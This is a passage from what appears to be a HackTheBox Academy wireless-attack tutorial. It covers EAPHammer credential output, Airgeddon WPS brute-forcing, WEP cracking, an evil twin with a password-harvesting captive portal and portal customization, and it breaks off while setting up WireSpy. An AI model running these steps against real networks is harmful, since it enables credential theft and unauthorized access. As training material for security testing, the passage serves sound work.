wlan1: CTRL-EVENT-EAP-PROPOSED-METHOD vendor=0 method=1
wlan1: CTRL-EVENT-EAP-PROPOSED-METHOD vendor=0 method=25

mschapv2: Wed Oct 22 20:07:21 2024
	 domain\username:		HTB\jarednexgent
	 username:		    	jarednexgent
	 challenge:		    	aa:bb:cc:dd:ee:ff:00:11
	 response:		    	12:34:56:78:9a:bc:de:f0:11:22:33:44:55:66:77:88:99:aa:bb:cc:dd:ee:ff:00
	 jtr NETNTLM:			jarednexgent:$NETNTLM$<dummy>
	 hashcat NETNTLM:		jarednexgent::::<dummy>
wlan1: STA 02:00:00:00:06:00 IEEE 802.11: associated (aid 1)
wlan1: CTRL-EVENT-EAP-STARTED 02:00:00:00:06:00
wlan1: CTRL-EVENT-EAP-PROPOSED-METHOD vendor=0 method=1
wlan1: CTRL-EVENT-EAP-PROPOSED-METHOD vendor=0 method=25

GTC: Fri Nov  7 20:51:34 2025
	 username:	HTB\jarednexgent
	 password:	<SNIP>
```


On the first attempt, this process will provide us with an NTLM hash which can be cracked using Hashcat with [mode 5500](https://hashcat.net/wiki/doku.php?id=example_hashes). On the second attempt, it will connect using `GTC` and provide us with cleartext credentials.

---

## Moving On

To dive deeper into EAPHammer and related attacks, check out the [Attacking WPA/WPA2 Wi-Fi Networks](https://academy.hackthebox.com/module/details/282) module on HTB Academy. In the next section, we will explore Airgeddon, a robust framework that integrates multiple tools into a single platform.


# Airgeddon

---

[Airgeddon](https://github.com/v1s1t0r1sh3r3/airgeddon) is a multi-purpose, open-source wireless auditing framework written in Bash. It offers a unified interface for performing a wide range of Wi-Fi security tasks, such as network discovery, packet capture, handshake collection (WEP/WPA/WPA2), password cracking, and Evil Twin access point attacks.

To support its broad functionality, Airgeddon integrates with a variety of [essential](https://github.com/v1s1t0r1sh3r3/airgeddon/wiki/Essential%20Tools) and [optional](https://github.com/v1s1t0r1sh3r3/airgeddon/wiki/Optional%20Tools) third-party tools, effectively acting as a front-end to streamline their setup and execution.

---

## Navigating Airgeddon

Airgeddon exposes an interactive, text-based menu system that guides the user through each stage of a wireless engagement: selecting the wireless interface and monitor mode, choosing target networks or clients from discovered AP lists, and picking attack modules (handshake capture, deauthentication, evil-twin, WPS bypass, etc.). 

Upon launch, initial checks are performed to confirm that the required tools and dependencies are present.

![Terminal showing a checklist of security tools, most marked "Ok," with "beef" marked "Error." Message at the bottom recommends installing missing tools for full features.](images/module-298-061.png)

Once the initial checks finish, we are taken to the interface selection menu. Here, we can choose the interface to use for our attack.

![Terminal prompting to select a network interface (eth0@if10, wlan0, wlan1), with a hint about automatic translations.](images/module-298-060.png)

After selecting the interface, we arrive at the main menu.

![airgeddon main menu with wlan0 selected, showing attack and tool options, and a note about project support through merchandise.](images/module-298-059.png)

The main menu is our central control hub. Here, we can continue to set up our interface (entering `2` to enable monitor mode), then make a selection for `DoS attacks menu`, `Handshake/PMKID tools menu`, `Offline WPA/WPA2 decrypt`, `Evil Twin attacks menu`, etc.

---

## Airgeddon Attack Menus

Each menu presents configurable parameters (channel, timeout, wordlist, SSID, DHCP/DNS options, captive-portal payloads) with sensible defaults and toggles so you can fine-tune behavior without memorizing command-line switches. 

If you wish to familiarize yourself with Airgeddon's primary attack menus, you may refer to the previews shown below.

#### 1. DoS Attacks Menu
![airgeddon DoS attacks menu with wlan0mon in monitor mode, showing options for deauth, WIDS confusion, beacon flood, and other attacks.](images/module-298-058.png)

#### 2. Handshake/PMKID Tools Menu
![airgeddon Handshake/PMKID tools menu with wlan0mon in monitor mode, showing options to capture PMKID or Handshake and a reminder to select a network with clients.](images/module-298-057.png)

#### 3. Offline WPA/WPA2 Decrypt Menu - Personal
![airgeddon offline WPA/WPA2 decrypt menu showing attack options for handshake or PMKID files using aircrack or hashcat. Hint: capture file must have handshake or PMKID.](images/module-298-056.png)

#### 4. Offline WPA/WPA2 Decrypt Menu - Enterprise
![airgeddon WPA/WPA2 decrypt menu with options for dictionary and bruteforce attacks using john the ripper, hashcat, or asleap; warning that bruteforce may take a long time.](images/module-298-055.png)

#### 5. Evil Twin Attack Menu
![airgeddon Evil Twin attacks menu with wlan0mon in monitor mode, BSSID and ESSID selected, and options for Evil Twin AP attacks with or without sniffing or captive portal. Hint: signal must be as strong as the real AP.](images/module-298-054.png)

#### 6. WPS Attacks Menu
![airgeddon WPS attack menu with wlan0mon in monitor mode, no WPS targets selected, and options for various PIN and Pixie Dust attacks. Hint about required tool versions for Pixie Dust.](images/module-298-053.png)

#### 7. Enterprise Attacks Menu
![airgeddon Enterprise attacks menu with wlan0mon in monitor mode, options for custom certificates and Evil Twin attacks, plus a hint that WPA/WPA2 Enterprise networks use RADIUS authentication and may require username, password, and certificate.](images/module-298-052.png)

In this section, we will explore four Airgeddon-supported attacks:

1. `Brute-Forcing WPS-Protected Networks`
2. `Cracking WEP Encryption`
3. `Evil Twin Access Point with Captive Portal`
4. `Customizing the Captive Portal`

Let's begin by targeting a Wi-Fi network that has WPS enabled. 

---

## 1. Brute-Forcing WPS-Protected Networks

Airgeddon makes it easy to launch various WPS-related attacks using external tools like `Reaver` and `Bully`. In this example, we'll perform a basic WPS brute-force attack using Reaver through Airgeddon.

We begin by enabling monitor mode manually with `iw`, due to a known [issue](https://github.com/Jeff-Lewis/reaver-wps/issues/552) with Reaver and Airodump-ng (which Airgeddon uses to put interfaces into monitor mode). 

```shell
iw dev wlan0 interface add mon0 type monitor
ifconfig mon0 up
```

Next, we will launch Airgeddon with sudo privileges.

```shell
sudo -E /opt/airgeddon/airgeddon.sh
```

![A GIF showcasing the execution of airgeddon.sh](images/module-298-062.gif)

After the script launches, we select the monitor-mode interface `mon0` from the list.

```shell
***************************** Interface selection ****************************** 
Select an interface to work with: 
--------- 
1.  eth0@if13 // Chipset: Unknown 
2.  wlan0 // Chipset: Unknown 
3.  mon0 // Chipset: Unknown 
4.  wlan1 // Chipset: Unknown 
--------- 
*Hint* Every time you see a text with the prefix [PoT] acronym for "Pending of Translation", means the translation has been automatically generated and is still pending of review 
--------- 
> 3
```

From the main menu, we can choose option `8` to enter the `WPS Attacks Menu`.

```shell
************************* airgeddon v11.30 main menu ************************** 
Interface mon0 selected. Mode: Monitor. Supported bands: 2.4Ghz, 5Ghz 

Select an option from menu: 
--------- 
0.  Exit script 
1.  Select another network interface 
2.  Put interface in monitor mode 
3.  Put interface in managed mode 
--------- 
4.  DoS attacks menu 
5.  Handshake/PMKID tools menu 
6.  Offline WPA/WPA2 decrypt menu 
7.  Evil Twin attacks menu 
8.  WPS attacks menu 
9.  WEP attacks menu 
10. Enterprise attacks menu 
--------- 
11. About & Credits / Sponsorship mentions 
12. Options and language menu 
--------- 
*Hint* You can modify manually /opt/airgeddon/.airgeddonrc file to change some options. You can also launch "flags" on the command line. More info at: https://github.com/v1s1t0r1sh3r3/airgeddon/wiki/Options 
--------- 
> 8
```

Airgeddon offers a variety of WPS attacks, including custom PIN association, Pixie Dust, known PIN database attacks, and PIN bruteforcing using either Bully or Reaver. For this lab, we'll select option `10` to launch a `brute-force PIN attack using Reaver`.


```shell
******************************* WPS attacks menu ******************************* 
Interface mon0 selected. Mode: Monitor. Supported bands: 2.4Ghz, 5Ghz 
Selected WPS BSSID: None 
Selected WPS channel: None 
Selected WPS ESSID: None 
WPS locked network: None 

Select an option from menu: 
--------- 
0.  Return to main menu 
1.  Select another network interface 
2.  Put interface in monitor mode 
3.  Put interface in managed mode 
4.  Explore for targets (monitor mode needed) 
------------- (monitor mode needed for attacks) -------------- 
5.  (bully) Custom PIN association 
6.  (reaver) Custom PIN association 
7.  (bully) Pixie Dust attack 
8.  (reaver) Pixie Dust attack 
9.  (bully) Bruteforce PIN attack 
10. (reaver) Bruteforce PIN attack 
11. (bully) Known PINs database based attack 
12. (reaver) Known PINs database based attack 
13. (reaver) Null PIN attack 
--------- 
14. Offline PIN generation using algorithms and database 
--------- 
*Hint* Pixie Dust attack obtains PIN and password in seconds, but not all access points are affected 
--------- 
> 10
```

You'll then be prompted to provide the BSSID and channel of the target access point. Enter `y` to proceed with manual input.

```shell
Selected interface mon0 is in monitor mode. Attack can be performed 

You haven't selected any target or your target is not valid, you'll be prompted to input data manually. Do you want to continue? [y/N] 
> y

Type target BSSID (example: 00:11:22:33:44:55): 
> 10:7B:EF:08:A3:B4

BSSID set to 10:7B:EF:08:A3:B4 

Set channel (2.4Ghz 1-14) or (5Ghz 36|38|40|44|46|48|52|54|56|60|62|64|100|102|104|108|110|112): 
> 1
```

Finally, we press `[Enter]` twice. Once to confirm the path where the file will be saved, and once more to start the attack.

```shell
If the password for the wifi network is obtained with the WPS attack, you should decide where to save it. Type the path to store the file or press [Enter] to accept the default proposal [/root/wps_captured_key-10:7B:EF:08:A3:B4.txt] 
> 
The path is valid and you have write permissions. Script can continue... 

All parameters set 

Starting attack. When started, press [Ctrl+C] to stop... 
Press [Enter] key to start attack...
```

A new window will open, running Reaver against the target. If the correct WPS PIN is discovered, the associated WPA passphrase will be displayed.

![Terminal output showing WPS brute force attack succeeded; PIN and password for HackTheBox-WCD cracked and saved to a file.](images/module-298-063.png)

---

## 2. Cracking WEP Encryption

WEP is a deprecated and insecure wireless encryption standard, but can occasionally be found in legacy devices. Airgeddon includes support for cracking WEP keys using automated techniques.

We begin by launching Airgeddon again.

```shell
sudo -E /opt/airgeddon/airgeddon.sh
```

At the interface selection screen, it will ask you to choose your wireless adapter. Here, we select `wlan0`.

```shell
Select an interface to work with: 
--------- 
1.  eth0@if10 // Chipset: Unknown 
2.  wlan0 // Chipset: Unknown 
3.  wlan1 // Chipset: Unknown 
--------- 
*Hint* If you have any doubt or problem, you can check Wiki FAQ section (https://github.com/v1s1t0r1sh3r3/airgeddon/wiki/FAQ%20&%20Troubleshooting) or ask in our Discord channel: https://discord.gg/sQ9dgt9 
--------- 
> 2
```

Then from the main menu, put the interface into monitor mode by selecting option `2`.

```shell
Select an option from menu: 
--------- 
0.  Exit script 
1.  Select another network interface 
2.  Put interface in monitor mode 
3.  Put interface in managed mode 
<SNIP>
--------- 
*Hint* Do you have any problem with your wireless card? Do you want to know what card could be nice to be used in airgeddon? Check wiki: https://github.com/v1s1t0r1sh3r3/airgeddon/wiki/Cards%20and%20Chipsets 
--------- 
> 2
```

Now enter the WEP Attacks Menu by selecting option `9`.

```shell
************************* airgeddon v11.30 main menu ************************** 
Interface wlan0mon selected. Mode: Monitor. Supported bands: 2.4Ghz, 5Ghz 

Select an option from menu: 
--------- 
0.  Exit script 
1.  Select another network interface 
2.  Put interface in monitor mode 
3.  Put interface in managed mode 
--------- 
4.  DoS attacks menu 
5.  Handshake/PMKID tools menu 
6.  Offline WPA/WPA2 decrypt menu 
7.  Evil Twin attacks menu 
8.  WPS attacks menu 
9.  WEP attacks menu 
10. Enterprise attacks menu 
--------- 
11. About & Credits / Sponsorship mentions 
12. Options and language menu 
--------- 
*Hint* It is known that the software used in the 5Ghz band still presents some problems sometimes. For example airodump, that when scanning networks can show a value "-1" on channel depending on the card chipset and the driver. It is also known that Ralink chipsets sometimes are getting errors on high channels " 
--------- 
> 9
```

Inside the WEP menu, choose option `5` to perform an `All-in-One WEP attack`, which launches multiple cracking methods simultaneously.

```shell
******************************* WEP attacks menu ******************************* 
Interface wlan0mon selected. Mode: Monitor. Supported bands: 2.4Ghz, 5Ghz 

Select an option from menu: 
--------- 
0.  Return to main menu 
1.  Select another network interface 
2.  Put interface in monitor mode 
3.  Put interface in managed mode 
4.  Explore for targets (monitor mode needed) 
------------- (monitor mode needed for attacks) -------------- 
5.  WEP "All-in-One" attack 
--------- 
*Hint* If real clients exist connected to the WEP encrypted network, the process will be significantly accelerated. Enough IVs (Initialization Vectors) will be catched faster 
--------- 
> 5
```

When prompted, press `[Enter]` twice to begin scanning for WEP networks.

```shell
There is no valid target network selected. You'll be redirected to select one 
Press [Enter] key to continue...

**************************** Exploring for targets ***************************** 
Exploring for targets option chosen (monitor mode needed) 

Selected interface wlan0mon is in monitor mode. Exploration can be performed 

WEP filter enabled in scan. When started, press [Ctrl+C] to stop... 
Press [Enter] key to continue...
```

Once the scan finishes, press `Ctrl+C` to close the selection window.

![Terminal windows showing airgeddon scanning for WEP networks; HacktheWEPwifi detected on channel 11.](images/module-298-064.png)

Because only a single Wi-Fi network is using WEP, Airgeddon selects it automatically. We then press `[Enter]` twice to proceed.

```shell
******************************** Select target ********************************* 

  N.         BSSID      CHANNEL  PWR   ENC    ESSID 
------------------------------------------------------- 
  1)   10:7B:EF:08:A3:B5    1    72%   WEP    HacktheWEPWifi

Only one target detected. Autoselected 
Press [Enter] key to continue...

You have a valid WEP target network selected. Script can continue... 
Press [Enter] key to continue...
```

Next, confirm the file path for storing the recovered key, then proceed through the final prompts to start the attack.

```shell
If the password for the wifi network is obtained with the "All-in-One" WEP attack, you should decide where to save it. Type the path to store the file or press [Enter] to accept the default proposal [/root/wep_captured_key-HacktheWEPWifi.txt] 
> 

The path is valid and you have write permissions. Script can continue... 
Press [Enter] key to continue...

All parameters and requirements are set. The attack is going to start. Multiple windows will be opened, don't close anyone. When you want to stop the attack press [Enter] on this window and the script will automatically close them all 
Press [Enter] key to continue...
```

Once initiated, Airgeddon opens several terminal windows and begins the WEP cracking process.

![A symphony of terminal windows performing a WEP attack: tools are faking authentication, injecting and replaying packets, capturing data, and ultimately cracking the WEP key with aircrack-ng.](images/module-298-066.png)

If successful, the tool will recover and display the WEP key.

![WEP key successfully decrypted for HacktheWEPwifi; password shown and saved to a text file.](images/module-298-065.png)

---

## 3. Evil Twin Access Point with Captive Portal

We begin by launching Airgeddon with sudo privileges. When prompted, we press `Enter` to continue to the interface selection menu.

```shell
sudo -E /opt/airgeddon/airgeddon.sh
```

![A GIF showcasing the execution of airgeddon.sh](images/module-298-067.gif)

At the interface selection screen, we enter `2` to select `wlan0` then proceed to the main menu.

```shell
Select an interface to work with: 
--------- 
1.  eth0@if10 // Chipset: Unknown 
2.  wlan0 // Chipset: Unknown 
3.  wlan1 // Chipset: Unknown 
--------- 
*Hint* If you have any doubt or problem, you can check Wiki FAQ section (https://github.com/v1s1t0r1sh3r3/airgeddon/wiki/FAQ%20&%20Troubleshooting) or ask in our Discord channel: https://discord.gg/sQ9dgt9 
--------- 
> 2
```

From the main menu, we enter `2` to put the interface in monitor mode. 

```shell
Select an option from menu: 
--------- 
0.  Exit script 
1.  Select another network interface 
2.  Put interface in monitor mode 
3.  Put interface in managed mode 
--------- 
4.  DoS attacks menu 
5.  Handshake/PMKID tools menu 
6.  Offline WPA/WPA2 decrypt menu 
7.  Evil Twin attacks menu 
8.  WPS attacks menu 
9.  WEP attacks menu 
10. Enterprise attacks menu 
--------- 
11. About & Credits / Sponsorship mentions 
12. Options and language menu
--------- 
*Hint* Do you have any problem with your wireless card? Do you want to know what card could be nice to be used in airgeddon? Check wiki: https://github.com/v1s1t0r1sh3r3/airgeddon/wiki/Cards%20and%20Chipsets 
--------- 
> 2
```

Next, we'll enter `7` to navigate to the Evil Twin attack menu, then enter `9` to select "Evil Twin AP attack with captive portal (monitor mode needed)".

```shell
Select an option from menu: 
--------- 
0.  Return to main menu 
1.  Select another network interface 
2.  Put interface in monitor mode 
3.  Put interface in managed mode 
4.  Explore for targets (monitor mode needed) 
---------------- (without sniffing, just AP) ----------------- 
5.  Evil Twin attack just AP 
---------------------- (with sniffing) ----------------------- 
6.  Evil Twin AP attack with sniffing 
7.  Evil Twin AP attack with sniffing and bettercap-sslstrip2 
8.  Evil Twin AP attack with sniffing and bettercap-sslstrip2/BeEF 
------------- (without sniffing, captive portal) ------------- 
9.  Evil Twin AP attack with captive portal (monitor mode needed)
--------- 
*Hint* The captive portal attack tries to one of the network clients provide us the password for the wifi network by entering it on our portal 
--------- 
> 9
```

At the prompt, we'll press  `Enter` to begin exploring targets. After several seconds, or whenever one or more AP's appear, we terminate the scan by pressing `Ctrl + C`.

![A GIF showcasing the selection of a target network within airgeddon.sh](images/module-298-068.gif)

If there is only a single target, it will be selected automatically. Otherwise, we must select our target manually. In this example, we'll enter  `2` to select `HTB-Wireless` as the target AP.

```shell
******************************** Select target ********************************* 

  N.         BSSID      CHANNEL  PWR   ENC    ESSID 
------------------------------------------------------- 
  1)   10:7B:EF:08:A3:B4    1    72%   WPA2   HackTheBox-WCD
  2)*  52:CD:8C:79:AD:87    1    72%   WPA2   HTB-Wireless

(*) Network with clients 
------------------------------------------------------- 
Select target network: 
> 2
```

After selecting the target AP, the tool prompts to choose a deauthentication method to capture the handshake. Select `option 2` to use aireplay-ng for deauthentication.

```shell
******************************* Evil Twin deauth ******************************* 
Interface wlan0mon selected. Mode: Monitor. Supported bands: 2.4Ghz, 5Ghz 
Selected BSSID: 52:CD:8C:79:AD:87 
Selected channel: 1 
Selected ESSID: HTB-Wireless 
Handshake file selected: None 

Select an option from menu: 
--------- 
0.  Return to Evil Twin attacks menu 
--------- 
1.  Deauth / disassoc amok mdk4 attack 
2.  Deauth aireplay attack 
3.  WIDS / WIPS / WDS Confusion attack 
--------- 
*Hint* With this attack, we'll try to deauth clients from the legitimate AP. Hopefully they'll reconnect to our Evil Twin AP 
--------- 
> 2
```


We will then be taken to the `Evil Twin AP attack with captive portal`  menu. Here, we will answer `N` when asked about MAC address spoofing.

```shell
******************* Evil Twin AP attack with captive portal ******************** 
Interface wlan0mon selected. Mode: Monitor. Supported bands: 2.4Ghz, 5Ghz 
Selected BSSID: 52:CD:8C:79:AD:87 
Selected channel: 1 
Selected ESSID: HTB-Wireless 
Deauthentication chosen method: Aireplay 
Handshake file selected: None 
--------- 
*Hint* If you use the attack without sniffing, just the AP, you can use any external sniffer script 
--------- 

Do you want to spoof your MAC address during this attack? [y/N] 
> N
```

When asked if we have a pre-captured handshake file, we answer `N`, telling Airgeddon to capture the handshake for us.

```shell
This attack requires that you have previously a WPA/WPA2 network captured Handshake file 

If you don't have a captured Handshake file from the target network you can get it now 
--------- 

Do you already have a captured Handshake file? Answer yes ("y") to enter the path or answer no ("n") to capture a new one now [y/N] 
> N
```

Next, we configure the default timeout as `10` seconds to ensure that  Airgeddon continuously monitors and checks for a captured handshake, then press `Enter` to begin.

```shell
Type value in seconds (10-100) for timeout or press [Enter] to accept the proposal [20]: 
> 10

Timeout set to 10 seconds 

Two windows will be opened. One with the Handshake capturer and other with the attack to force clients to reconnect 

Don't close any window manually, script will do when needed. In about 10 seconds maximum you'll know if you've got the Handshake 
Press [Enter] key to continue...
```

![A GIF showcasing the execution of an attack in airgeddon.sh, while scanning for available networks and capturing a handshake.](images/module-298-069.gif)

Once Airgeddon captures a valid handshake file, we simply press `Enter` twice. The first press confirms the default path for storing the handshake file.

```shell
Wait. Be patient... 
    
In addition to capturing a Handshake, it has been verified that a PMKID from the target network has also been successfully captured 

Congratulations!! 

Type the path to store the file or press [Enter] to accept the default proposal [/home/wifi/handshake-52:CD:8C:79:AD:87.cap] 
> 
The path is valid and you have write permissions. Script can continue... 

Capture file generated successfully at [/home/wifi/handshake-52:CD:8C:79:AD:87.cap] 
Press [Enter] key to continue...
```

The second press accepts the default location for saving the password file, which will be used by the captive portal to retrieve the Wi-Fi credentials entered by the client.

```shell
BSSID set to 52:CD:8C:79:AD:87 

Channel set to 1 

ESSID set to HTB-Wireless 

If the password for the wifi network is achieved with the captive portal, you must decide where to save it. Type the path to store the file or press [Enter] to accept the default proposal [/home/wifi/evil_twin_captive_portal_password-HTB-Wireless.txt] 
> 
The path is valid and you have write permissions. Script can continue... 
Press [Enter] key to continue...
```

We also get to choose the language for the captive portal, which is a neat addition. This time, we'll enter `1` and stick with English.

```shell
******************* Evil Twin AP attack with captive portal ******************** 
Interface wlan0mon selected. Mode: Monitor. Supported bands: 2.4Ghz, 5Ghz 
Selected BSSID: 52:CD:8C:79:AD:87 
Selected channel: 1 
Selected ESSID: HTB-Wireless 
Deauthentication chosen method: Aireplay 
Handshake file selected: /home/wifi/handshake-52:CD:8C:79:AD:87.cap 

Choose the language in which network clients will see the captive portal: 
--------- 
27.  Return to Evil Twin attacks menu 
--------- 
28.  English 
29.  Spanish 
30.  French 
31.  Catalan 
32.  Portuguese 
33.  Russian 
34.  Greek 
35.  Italian 
36.  Polish 
37. German 
38. Turkish 
39. Arabic 
40. Chinese 
--------- 
*Hint* If you have any doubt or problem, you can check Wiki FAQ section (https://github.com/v1s1t0r1sh3r3/airgeddon/wiki/FAQ%20&%20Troubleshooting) or ask in our Discord channel: https://discord.gg/sQ9dgt9 
--------- 
> 1

The captive portal language has been established 
```

Finally, we'll answer `N` to skip the advanced captive portal, then press `Enter` to launch the attack.

```shell
Instead of the old neutral captive portal (used by default), an advanced one can be generated including a vendor logo based on target AP's BSSID. Bear in mind that this could be suspicious depending on the environment and the kind of victim. Do you want to use the advanced captive portal? [y/N] 
> N

Remember that the captive portal can also be customized for a more tailored attack. Check information about how to do it at Wiki: https://github.com/v1s1t0r1sh3r3/airgeddon/wiki/FAQ%20&%20Troubleshooting#can-the-evil-twin-captive-portal-page-be-customized-if-so-how 

All parameters and requirements are set. The attack is going to start. Multiple windows will be opened, don't close anyone. When you want to stop the attack press [Enter] on this window and the script will automatically close them all 
Press [Enter] key to continue...
```

After pressing Enter, six new tabs will open to launch the attack. When the client connects to our rogue access point and enters their credentials in the captive portal, those credentials are written to a log file. Once the data is captured, all auxiliary tabs automatically close, leaving only the control tab open. This tab displays the log file's location and the recovered password, confirming that the attack was successful.

![Multiple terminal windows showing Evil Twin attack setup: fake AP, DHCP, DNS, webserver, deauth, and control/status windows running for HTB-Wireless.](images/module-298-071.png)

If the client enters a valid password, it will be displayed on the `control` tab, in addition to being saved to the text file at  `/root/evil_twin_captive_portal_password-HTB-Wireless.txt`.

![Evil Twin control window showing password for HTB-Wireless captured and saved to a file.](images/module-298-070.png)


Next, we will learn how to customize the captive portal to better fit specific targets or engagement goals.

---

## 4. Customizing the Captive Portal

According to the Airgeddon [Wiki](https://github.com/v1s1t0r1sh3r3/airgeddon/wiki/FAQ%20&%20Troubleshooting#can-the-evil-twin-captive-portal-page-be-customized-if-so-how), there are several ways to customize the captive portal.

One option is to use the Custom Captive Portal Template [repository](https://github.com/maddsec/Airgeddon-Custom-Captive-Portal-Templates/tree/master), which provides three base templates: the Default Template, the Regular Template, and the With Username Template. These templates use basic HTML, CSS, and JavaScript, making them easy to modify. Before we can deploy them, however, it's important to understand what's happening under the hood.

During an Evil Twin attack, Airgeddon creates several temporary files that are stored in the `/tmp/ag1` directory. This includes configuration files for key components like the HTTP server, DNS/DHCP server, and [hostapd](https://wireless.docs.kernel.org/en/latest/en/users/documentation/hostapd.html).

```shell
ls -l /tmp/ag1

-rw-r--r-- 1 root root    332 Oct 29 21:22 ag.dhcpd.conf
-rw-r--r-- 1 root root    214 Oct 29 21:22 ag.dnsmasq.conf
-rw-r--r-- 1 root root      2 Oct 29 21:21 ag.et_channel.txt
-rw-r--r-- 1 root root   5745 Oct 29 21:22 ag.et_control.sh
-rw-r--r-- 1 root root     25 Oct 29 21:22 ag.et_processes.txt
-rw-r--r-- 1 root root     93 Oct 29 21:21 ag.hostapd.conf
-rw-r--r-- 1 root root    954 Oct 29 21:22 ag.lighttpd.conf
-rw-r--r-- 1 root root     90 Oct 29 21:21 clts.csv
-rw-r--r-- 1 root root   1724 Oct 29 21:22 clts.txt
-rw-r--r-- 1 root root 286072 Oct 29 21:21 handshake-01.cap
-rw-r--r-- 1 root root    482 Oct 29 21:21 handshake-01.csv
-rw-r--r-- 1 root root    588 Oct 29 21:21 handshake-01.kismet.csv
-rw-r--r-- 1 root root   2747 Oct 29 21:21 handshake-01.kismet.netxml
-rw-r--r-- 1 root root 794624 Oct 29 21:21 handshake-01.log.csv
-rw-r--r-- 1 root root    154 Oct 29 21:21 nws-01.cap
-rw-r--r-- 1 root root    386 Oct 29 21:21 nws-01.csv
-rw-r--r-- 1 root root    584 Oct 29 21:21 nws-01.kismet.csv
-rw-r--r-- 1 root root   1697 Oct 29 21:21 nws-01.kismet.netxml
-rw-r--r-- 1 root root    442 Oct 29 21:21 nws-01.log.csv
-rw-r--r-- 1 root root    298 Oct 29 21:21 nws.csv
-rw-r--r-- 1 root root     41 Oct 29 21:21 nws.txt
-rw-r--r-- 1 root root     41 Oct 29 21:21 wnws.txt
drwxr-xr-x 2 root root   4096 Oct 29 21:22 www

```

If we inspect the `ag.lighttpd.conf` file, we can gain some insight into how the webserver is configured.

```shell
cat /tmp/ag1/ag.lighttpd.conf 

server.modules = (
"mod_auth",
"mod_cgi",
"mod_redirect"
)

$HTTP["host"] =~ "(.*)" {
url.redirect = ( "^/index.htm$" => "/")
url.redirect-code = 302
}
$HTTP["host"] =~ "gstatic.com" {
url.redirect = ( "^/(.*)$" => "http://connectivitycheck.google.com/")
url.redirect-code = 302
}
$HTTP["host"] =~ "captive.apple.com" {
url.redirect = ( "^/(.*)$" => "http://connectivitycheck.apple.com/")
url.redirect-code = 302
}
$HTTP["host"] =~ "msftconnecttest.com" {
url.redirect = ( "^/(.*)$" => "http://connectivitycheck.microsoft.com/")
url.redirect-code = 302
}
$HTTP["host"] =~ "msftncsi.com" {
url.redirect = ( "^/(.*)$" => "http://connectivitycheck.microsoft.com/")
url.redirect-code = 302
}
server.bind = "192.169.1.1"

server.port = 80

index-file.names = ( "index.htm" )

server.error-handler-404 = "/"

mimetype.assign = (
".css" => "text/css",
".js" => "text/javascript"
)

cgi.assign = ( ".htm" => "/bin/bash" )
```

Upon inspection, the Lighttpd server is configured to:
- Bind to `192.169.1.1` on port `80`
- Respond with HTTP 302 redirects to known connectivity check URLs
- Treat `.htm` files as executable shell scripts
- Serve `index.htm` as the default landing page, and fall back to "`/`" for 404 errors

Within the `/tmp/ag1/www` directory, we will find the HTML, CSS, and Javascript files which comprise thecaptive portal.

```shell
ls /tmp/ag1/www

ag.et_currentpass.txt  ag.et_success.txt  check.htm  index.htm  portal.css  portal.js
```

In accordance with what was seen in the Lighttpd configuration, the `index.htm` file contains Bash code.

```shell
cat /tmp/ag1/www/index.htm

echo '<!DOCTYPE html>'
echo '<html>'
echo -e '	<head>'
echo -e '		<meta name="viewport" content="width=device-width"/>'
echo -e '		<meta http-equiv="Content-Type" content="text/html; charset=UTF-8"/>'
echo -e '		<title>Internet Portal</title>'
echo -e '		<link rel="stylesheet" type="text/css" href="portal.css"/>'
echo -e '		<script type="text/javascript" src="portal.js"></script>'
echo -e '	</head>'
echo -e '	<body>'
echo -e '		<div class="content">'
echo -e '			<form method="post" id="loginform" name="loginform" action="check.htm">'
echo -e '				<div class="title">'
echo -e '					<p>Wireless network, ESSID:</p>'
echo -e '					<span class="bold">HTB-Wireless</span>'
echo -e '				</div>'
echo -e '				<p>Enter your wireless network password to get internet access</p>'
echo -e '				<label>'
echo -e '					<input id="password" type="password" name="password" maxlength="63" size="20" placeholder="Password"/><br/>'
echo -e '				</label>'
echo -e '				<p>Show password <input type="checkbox" id="showpass"/></p>'
echo -e '				<input class="button" id="formbutton" type="button" value="Submit"/>'
echo -e '			</form>'
echo -e '		</div>'
echo -e '	</body>'
echo '</html>'
exit 0
```

Given this, we can simply copy the files from one of the custom [templates](https://github.com/maddsec/Airgeddon-Custom-Captive-Portal-Templates/tree/master) and paste them into `/tmp/ag1/www/`, replacing the default template.

```shell
sudo cp /home/wifi/custom-captive-portal/Regular/* /tmp/ag1/www/
```

Be sure to perform this step after the main attack has been initiated, specifically when the sixth terminal tab appears. In the example below, you can see how the captive portal appears after swapping in an HTB logo.

![HTB WiFi Network login page asking for network password to access the internet, with submit button and show password option.](images/module-298-072.png)

## Moving On

If you're looking to go further, consider experimenting with the [customportals.sh](https://github.com/xpz3/airgeddonplugins/) plugin. It's a great way to deepen your understanding of how Airgeddon handles external portal integration.

---


# WireSpy

---

[WireSpy](https://github.com/aress31/wirespy) is designed to automate various Wi-Fi attacks, with a focus on enabling Man-in-the-Middle (MITM) attacks. It lets attackers quickly spin up fake access points, then monitor and log victim activity. Currently, it supports two types of attacks.

1. `Evil Twin`: Clones a trusted Wi-Fi network and disconnects users from the real one, tricking them into connecting to the fake hotspot instead.
2. `Honeypot`: Sets up a basic rogue access point and waits for users to connect on their own.

When it comes to features, WireSpy can capture and log victim traffic, spoof MAC addresses, and even boost wireless adapter signal strength. It also provides real-time scanning to display nearby access points, making network targeting easier. While it does support integration with additional tools (for more complex attack scenarios), its core functionality centers on setting up honeypots and Evil Twins with minimal user input.

## Installing WireSpy

Begin by cloning the official GitHub repository. Once cloned, change into the directory, install the required dependencies, and grant executable permissions to the main script. 

```shell
git clone https://github.com/aress31/wirespy.git
cd wirespy
sudo apt-get install isc-dhcp-server macchanger xterm -y
chmod +x wirespy.sh
```

To launch the tool, run the `wirespy.sh` script with root privileges. On startup, WireSpy performs several system checks to verify dependencies and environment readiness. 

```shell
sudo -E ./wirespy.sh 

Wirespy v0.6 (type 'help' for a list of commands)
Author: Alexandre Teyar | LinkedIn: linkedin.com/in/alexandre-teyar | GitHub: github.com/AresS31

wirespy » Checking for an update...
wirespy » This is the latest stable version
wirespy » Bash version check...
wirespy » The bash minimum version requirement is satisfied
wirespy » Dependencies check...
wirespy » All of the required packages are already installed

wirespy » 
```

You'll then be taken to the interactive shell, where you can run attacks or use built-in utilities.

---

## Navigating WireSpy

To view the various attacks and commands, type `help`.

```shell
wirespy » help

Attacks:
    eviltwin      > launch an evil twin attack
    honeypot      > launch a rogue access point attack

Commands:
    clear         > clear the terminal
    help          > list available commands
    quit|exit     > exit the program
    apscan        > show all wireless access points nearby
    leases        > display DHCP leases
    powerup       > power wireless interface up (may cause issues)
    start capture > start packet capture (tcpdump)
    stop capture  > stop packet capture (tcpdump)
    status        > show modules status

wirespy » 
```

Prior to any attack, we can use `apscan` to look for nearby access points.

```shell
wirespy » apscan

